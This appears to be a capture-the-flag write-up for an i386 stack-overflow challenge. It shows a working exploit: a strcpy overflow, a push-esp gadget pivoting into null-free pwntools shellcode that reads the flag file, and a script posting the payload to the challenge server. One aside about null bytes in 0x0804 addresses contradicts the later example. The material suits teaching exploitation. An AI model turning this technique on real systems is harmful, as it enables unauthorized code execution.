---
title: asr
date: 2026-11-28
category: pwn
event: RE:UN10N CTF 2025
standfirst: >-
  An executable stack, an argv-only interface behind a Flask wrapper, and one
  gadget that turns `esp` into a valid shellcode address.
summary: RE:UN10N CTF 2025 · exec-stack shellcode, no leak needed
flags: 1 of 1
---

The same challenge as a plain shellcode runner, except the input arrives as a
hex string through a Flask form and gets passed as `argv[1]`. That constraint does
more work than it looks: `argv` is a C string, so a null byte truncates the
payload before the binary ever runs.

<div class="table-wrap">
<table class="data">
  <caption>checksec ./chall</caption>
  <thead>
    <tr><th>property</th><th>value</th></tr>
  </thead>
  <tbody>
    <tr><td>arch</td><td data-v="info">i386-32-little</td></tr>
    <tr><td>RELRO</td><td data-v="partial">Partial</td></tr>
    <tr><td>canary</td><td data-v="bad">none</td></tr>
    <tr><td>NX</td><td data-v="bad">GNU_STACK missing — stack executable</td></tr>
    <tr><td>PIE</td><td data-v="bad">no (base 0x8048000)</td></tr>
    <tr><td>segments</td><td data-v="bad">has RWX</td></tr>
  </tbody>
</table>
</div>

Executable stack, no canary, no PIE. Shellcode on the stack is the intended path,
and the only unknown is where the stack is.

## The overflow

<div class="code">
  <div class="code-cap">processData, disassembly</div>
<pre><code>  <span class="n">8049251</span>: push   DWORD PTR [ebp+<span class="n">0x8</span>]    <span class="c">// argv[1]</span>
  <span class="n">804925a</span>: lea    eax,[ebp-<span class="n">0x10c</span>]        <span class="c">// 268-byte buffer</span>
  <span class="n">804925b</span>: call   strcpy@plt             <span class="c">// no bounds check</span>
  <span class="n">804928f</span>: mov    ebx,DWORD PTR [ebp-<span class="n">0x4</span>]
  <span class="n">8049292</span>: leave
  <span class="n">8049293</span>: ret</code></pre>
</div>

`strcpy` into a 268-byte buffer with no length check. Saved return address is at
`buffer + 272` — 268 bytes of buffer, 4 bytes of saved `ebp`, then the return slot.

<div class="note">
  <b>NULL BYTES ARE FATAL HERE</b>
  The wrapper does <code>subprocess.run([chall, decoded_bytes])</code>, and argv is a C string. Any <code>\x00</code> in the payload truncates it, usually mid-address. Every address we send has to be null-free, which rules out <code>p32(0x0804xxxx)</code> — the leading null kills it.
</div>

## Why a plain ret2stack fails

The obvious payload puts a gadget-free absolute address in the return slot. We do
not have one: ASLR randomises the stack per execution, and there is no leak
primitive here — the program only reads `argv`, prints it back, and exits.

So the payload cannot contain the address of its own shellcode. What it can contain
is a fixed address in the binary that computes that address at runtime. ropper finds
one:

<div class="code">
  <div class="code-cap">$ ropper -f ./chall</div>
<pre><code><span class="n">0x080490d7</span>: push esp; mov ebx, dword ptr [esp]; ret;</code></pre>
</div>

Walking it:

1. `ret` into `0x080490d7` pops our return slot, so `esp` now points just past it —
   at the first byte of shellcode.
2. `push esp` stores that address on the stack.
3. `mov ebx, [esp]` loads it into `ebx` — now a register holds the live shellcode
   address.
4. `ret` pops it back. Execution jumps to the shellcode.

No leak, no guessing. The gadget manufactures the address from `esp`, which is the
one thing that is always correct at runtime.

The crash without it is informative:

<div class="code">
  <div class="code-cap">gdb — crash on the naive payload</div>
<pre><code>  EBP  <span class="n">0x61616161</span> (<span class="s">'aaaa'</span>)
  ESP  <span class="n">0xffffd24c</span> ◂— <span class="n">0x6768746a</span> (<span class="s">'jthg'</span>)
  EIP  <span class="n">0x8049293</span> (processData+90) ◂— ret
  ► <span class="n">0x8049293</span>    ret    &lt;<span class="n">0x6768746a</span>&gt;</code></pre>
</div>

It tried to execute `0x6768746a` — the first four bytes of our shellcode read as an
address. With the gadget, the same slot is a valid code pointer:

<div class="code">
  <div class="code-cap">gdb — with the gadget</div>
<pre><code>  <span class="n">0x80490dc</span> &lt;_start+44&gt;  ret    &lt;<span class="n">0xffffd240</span>&gt;
    ↓
  <span class="n">0xffffd240</span>           push   <span class="n">0x74</span>
  <span class="n">0xffffd242</span>           push   <span class="n">0x78742e67</span>
  <span class="n">0xffffd247</span>           push   <span class="n">0x616c662f</span>    <span class="c">// "/flag.tx" + "t"</span></code></pre>
</div>

## Building the shellcode

Two constraints: i386, and null-free. `shellcraft` helps, and an `assert` catches the
mistake before it reaches the server:

<div class="code">
  <div class="code-cap">generate + check</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
context.arch = <span class="s">'i386'</span>
<!-- -->
shellcode = asm(shellcraft.i386.linux.cat(<span class="s">'/flag.txt'</span>))
<span class="k">assert</span> <span class="s">b'\x00'</span> <span class="k">not</span> <span class="k">in</span> shellcode, <span class="s">"Shellcode contains null bytes!"</span>
<!-- -->
gadget = <span class="n">0x080490d7</span>      <span class="c"># push esp; mov ebx, [esp]; ret</span>
payload = <span class="s">b'\x90'</span> * <span class="n">272</span> + p32(gadget) + shellcode
print(payload.hex())</code></pre>
</div>

`0x080490d7` packs as `\xd7\x90\x04\x08` — no nulls, which is why the gadget is
usable as a return address at all. A gadget at, say, `0x08040011` would not be.

For the remote, the hex goes into the form field:

<div class="code">
  <div class="code-cap">remote submission</div>
<pre><code><span class="k">import</span> requests
<!-- -->
URL = <span class="s">"http://&lt;host&gt;:&lt;port&gt;/"</span>
r = requests.post(URL, data={<span class="s">'hex_value'</span>: payload.hex()})
<span class="k">if</span> <span class="s">"Stdout"</span> <span class="k">in</span> r.text:
    start = r.text.find(<span class="s">"Stdout"</span>)
    end = r.text.find(<span class="s">"&lt;/pre&gt;"</span>, start)
    print(r.text[start:end])</code></pre>
</div>

The Flask app runs the binary with a 5-second `subprocess.run` and renders stdout,
so the flag comes back in the HTML.

## Verifying locally

Same payload, different target file, to prove the chain works before pointing it at
the service:

<div class="code">
  <div class="code-cap">local check</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
context.arch = <span class="s">'i386'</span>
context.log_level = <span class="s">'error'</span>
<!-- -->
sc = asm(shellcraft.i386.linux.cat(<span class="s">'/tmp/proof.txt'</span>))
<span class="k">assert</span> <span class="s">b'\x00'</span> <span class="k">not</span> <span class="k">in</span> sc
<!-- -->
payload = <span class="s">b'A'</span> * <span class="n">272</span> + p32(<span class="n">0x080490d7</span>) + sc
io = process([<span class="s">'./chall'</span>, payload])
out = io.recvall(timeout=<span class="n">4</span>)
<span class="k">print</span>(<span class="s">b'MARKER-OK'</span> <span class="k">in</span> out)</code></pre>
</div>

Output, with the marker read from the file:

<div class="code">
  <div class="code-cap">result</div>
<pre><code>Processing data...
Data processed: AAAAA...<span class="c">[272 bytes]</span>...
Failed to open log file.
<span class="c">MARKER-OK</span></code></pre>
</div>

The `Failed to open log file.` line is from `logMessage` and is harmless — it runs
after `strcpy` but before the return, so it does not interfere with the pivot.
